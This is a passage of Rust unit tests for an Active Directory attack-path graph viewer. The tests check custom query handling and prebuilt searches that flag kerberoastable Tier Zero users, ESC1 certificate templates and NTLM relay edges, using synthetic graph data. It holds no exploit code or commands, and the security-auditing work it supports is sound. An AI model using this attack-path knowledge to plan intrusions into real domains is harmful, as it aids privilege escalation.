        assert_eq!(state.message, "cannot save an empty query");
        assert!(state.pending_custom_query.is_none());

        state.query = "nodes(kind=Group)".to_owned();
        ui_start_custom_query_save(&mut state);
        ui_save_pending_custom_query(&mut state).unwrap();
        assert_eq!(state.message, "custom query name cannot be empty");
        assert!(state.custom_queries.is_empty());
    }

    #[test]
    fn custom_query_delete_confirmation_only_persists_on_yes() {
        let config_dir = std::env::temp_dir().join(format!(
            "artblood-custom-query-delete-test-{}",
            std::process::id()
        ));
        let config_path = config_dir.join("custom_queries.json");
        let _ = fs::remove_dir_all(&config_dir);
        let mut state = UiState::new();
        state.custom_queries_path = config_path.clone();
        state.custom_queries = vec![UiCustomQuery {
            name: "Test query".to_owned(),
            query: "nodes(kind=Computer)".to_owned(),
        }];
        ui_save_custom_queries(&config_path, &state.custom_queries).unwrap();

        state.pending_custom_query_delete = Some(0);
        ui_show_custom_query_delete_confirmation(&mut state);
        assert_eq!(state.center_title, "Delete Custom Query");
        assert!(matches!(
            state.center_clicks.get(&3),
            Some(UiClickAction::ConfirmDeleteCustomQuery)
        ));
        ui_cancel_custom_query_delete(&mut state);
        assert_eq!(ui_load_custom_queries(&config_path).unwrap().len(), 1);

        state.pending_custom_query_delete = Some(0);
        ui_confirm_custom_query_delete(&mut state).unwrap();
        assert!(ui_load_custom_queries(&config_path).unwrap().is_empty());

        fs::remove_dir_all(config_dir).unwrap();
    }

    #[test]
    fn custom_query_config_reports_malformed_json() {
        let config_dir = std::env::temp_dir().join(format!(
            "artblood-custom-query-invalid-test-{}",
            std::process::id()
        ));
        let config_path = config_dir.join("custom_queries.json");
        let _ = fs::remove_dir_all(&config_dir);
        fs::create_dir_all(&config_dir).unwrap();
        fs::write(&config_path, "not json").unwrap();
        assert!(ui_load_custom_queries(&config_path).is_err());
        fs::remove_dir_all(config_dir).unwrap();
    }

    #[test]
    fn left_prebuilt_search_names_use_one_stable_color() {
        let colored =
            ui_colorize_segment("  Enrollment rights on published ESC1 certificate templates");

        assert!(colored.contains(&ui_ansi_fg(UI_COLOR_DEFAULT)));
        assert!(!colored.contains(&ui_ansi_fg(UI_COLOR_RELATION)));
        assert!(!colored.contains(&ui_ansi_fg(UI_COLOR_NUMBER)));
        assert!(!colored.contains(&ui_ansi_fg(UI_COLOR_OBJECT)));
    }

    #[test]
    fn every_prebuilt_search_executes_on_an_empty_graph() {
        let graph = GraphBuilder::new().finish().unwrap();
        for search in ui_prebuilt_searches() {
            let mut state = UiState::new();
            ui_run_prebuilt_action(&graph, &mut state, search)
                .unwrap_or_else(|error| panic!("{} failed: {error:#}", search.title));
            assert_eq!(
                state.query, search.query,
                "{} did not set query",
                search.title
            );
        }
    }

    #[test]
    fn every_editable_prebuilt_query_parses_and_executes() {
        let graph = GraphBuilder::new().finish().unwrap();
        let mut editable = 0;

        for search in ui_prebuilt_searches() {
            if search.query.starts_with("pb ") {
                continue;
            }
            editable += 1;
            execute_query(&graph, search.query)
                .unwrap_or_else(|error| panic!("{} query failed: {error:#}", search.title));
        }

        assert_eq!(editable, 7);
    }

    #[test]
    fn every_prebuilt_query_rerun_preserves_results() {
        let graph = GraphBuilder::new().finish().unwrap();
        for search in ui_prebuilt_searches() {
            let mut selected = UiState::new();
            ui_run_prebuilt_action(&graph, &mut selected, search).unwrap();

            let mut rerun = UiState::new();
            ui_run_query(&graph, &mut rerun, search.query).unwrap();

            assert_eq!(
                selected.center_lines, rerun.center_lines,
                "{} changed results when rerun",
                search.title
            );
            assert_eq!(
                selected.center_stats, rerun.center_stats,
                "{} changed stats when rerun",
                search.title
            );
        }
    }

    #[test]
    fn domain_users_exposure_uses_sid_and_splits_servers_from_workstations() {
        let mut builder = GraphBuilder::new();
        let mut domain_users = NodeDraft::new(NodeKind::Group, "RENAMED GROUP@CORP.LOCAL");
        domain_users.sid = Some("S-1-5-21-1-513".to_owned());
        let domain_users = builder.add_or_get_node(domain_users).unwrap();

        let os_key = builder.intern("operatingsystem").unwrap();
        let workstation_os = builder.intern("Windows 11 Enterprise").unwrap();
        let server_os = builder.intern("Windows Server 2022 Datacenter").unwrap();
        let mut workstation = NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL");
        workstation
            .props
            .insert(os_key, PropertyValue::String(workstation_os));
        let workstation = builder.add_or_get_node(workstation).unwrap();
        let mut server = NodeDraft::new(NodeKind::Computer, "SRV01.CORP.LOCAL");
        server
            .props
            .insert(os_key, PropertyValue::String(server_os));
        let server = builder.add_or_get_node(server).unwrap();
        for (target, kind) in [
            (workstation, EdgeKind::AdminTo),
            (workstation, EdgeKind::CanRDP),
            (server, EdgeKind::CanRDP),
        ] {
            builder
                .add_edge(
                    domain_users,
                    target,
                    kind,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        assert_eq!(ui_domain_users_groups(&graph), vec![domain_users]);
        assert_eq!(
            ui_domain_users_exposure_edges(&graph, UiDomainUsersExposure::LocalAdmin).len(),
            1
        );
        let workstations =
            ui_domain_users_exposure_edges(&graph, UiDomainUsersExposure::RdpWorkstations);
        let servers = ui_domain_users_exposure_edges(&graph, UiDomainUsersExposure::RdpServers);
        assert_eq!(graph.edge(workstations[0]).unwrap().dst, workstation);
        assert_eq!(graph.edge(servers[0]).unwrap().dst, server);
    }

    #[test]
    fn domain_trust_edges_display_target_domain_name_instead_of_sid() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "M3C.LOCAL"))
            .unwrap();
        let mut target =
            NodeDraft::new(NodeKind::Domain, "S-1-5-21-2011815209-557191040-1566801441");
        target.object_id = Some("S-1-5-21-2011815209-557191040-1566801441".to_owned());
        target.sid = target.object_id.clone();
        let target = builder.add_or_get_node(target).unwrap();
        let name_key = builder.intern("TargetDomainName").unwrap();
        let name = builder.intern("PARTNER.LOCAL").unwrap();
        let mut props = BTreeMap::new();
        props.insert(name_key, PropertyValue::String(name));
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::CrossForestTrust,
                EdgeFlags::default(),
                props,
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let state = UiState::new();

        let line = &ui_edge_lines(&graph, &state, &[edge])[0].text;
        assert_eq!(
            line,
            "[Domain] M3C.LOCAL --> CrossForestTrust --> [Domain] PARTNER.LOCAL"
        );
    }

    #[test]
    fn recursive_high_value_membership_finds_kerberoastable_users() {
        let mut builder = GraphBuilder::new();
        let mut tier_zero = NodeDraft::new(NodeKind::Group, "TIER ZERO@CORP.LOCAL");
        tier_zero.flags.set(NodeFlags::TIER_ZERO, true);
        let tier_zero = builder.add_or_get_node(tier_zero).unwrap();
        let nested = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "NESTED@CORP.LOCAL"))
            .unwrap();
        let mut user = NodeDraft::new(NodeKind::User, "SPN.USER@CORP.LOCAL");
        user.flags.set(NodeFlags::ENABLED, true);
        user.flags.set(NodeFlags::KERBEROASTABLE, true);
        let user = builder.add_or_get_node(user).unwrap();
        for (source, target) in [(nested, tier_zero), (user, nested)] {
            builder
                .add_edge(
                    source,
                    target,
                    EdgeKind::MemberOf,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        let effective = ui_effective_high_value_principals(&graph);
        assert!(effective.contains(&tier_zero));
        assert!(effective.contains(&nested));
        assert!(effective.contains(&user));

        let detail = ui_right_node_detail_lines(&graph, user).unwrap().join("\n");
        assert!(detail.contains("Tier Zero: true"));
        assert!(detail.contains("High Value: true"));

        let mut state = UiState::new();
        state.selected = Some(user);
        let tier_filter =
            ui_query_filter_for_right_line(&graph, &state, "Tier Zero: true").unwrap();
        let high_filter =
            ui_query_filter_for_right_line(&graph, &state, "High Value: true").unwrap();
        assert_eq!(tier_filter.value, QueryLiteral::Bool(true));
        assert_eq!(high_filter.value, QueryLiteral::Bool(true));
    }

    #[test]
    fn certificate_and_ntlm_searches_use_properties_and_raw_relationships() {
        let mut builder = GraphBuilder::new();
        let bool_key = builder.intern("enrolleesuppliessubject").unwrap();
        let eku_key = builder.intern("extendedkeyusage").unwrap();
        let eku = builder.intern("Client Authentication").unwrap();
        let cas_key = builder.intern("cas").unwrap();
        let cas = builder.intern("[\"CA01@CORP.LOCAL\"]").unwrap();
        let mut template = NodeDraft::new(NodeKind::CertTemplate, "USER@CORP.LOCAL");
        template.props.insert(bool_key, PropertyValue::Bool(true));
        template.props.insert(eku_key, PropertyValue::String(eku));
        template.props.insert(cas_key, PropertyValue::String(cas));
        let template = builder.add_or_get_node(template).unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                user,
                template,
                EdgeKind::Enroll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();

        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS02.CORP.LOCAL"))
            .unwrap();
        let raw_key = builder.intern("raw_kind").unwrap();
        let raw_kind = builder.intern("CoerceAndRelayNTLMToSMB").unwrap();
        let mut props = BTreeMap::new();
        props.insert(raw_key, PropertyValue::String(raw_kind));
        let relay_edge = builder
            .add_edge(
                computer,
                target,
                EdgeKind::Unknown,
                EdgeFlags::default(),
                props,
            )
            .unwrap();
        let graph = builder.finish().unwrap();

        assert!(ui_cert_template_has_check(&graph, template, "ESC1"));
        assert_eq!(
            ui_certificate_enrollment_edges(&graph, |id| {
                ui_cert_template_has_check(&graph, id, "ESC1")
            }),
            vec![0]
        );
        assert!(ui_edge_raw_kind(&graph, relay_edge)
            .unwrap()
            .contains("COERCEANDRELAYNTLMTOSMB"));
        assert_eq!(
            ui_edge_display_kind(&graph, relay_edge),
            "CoerceAndRelayNTLMToSMB"
        );
    }
}
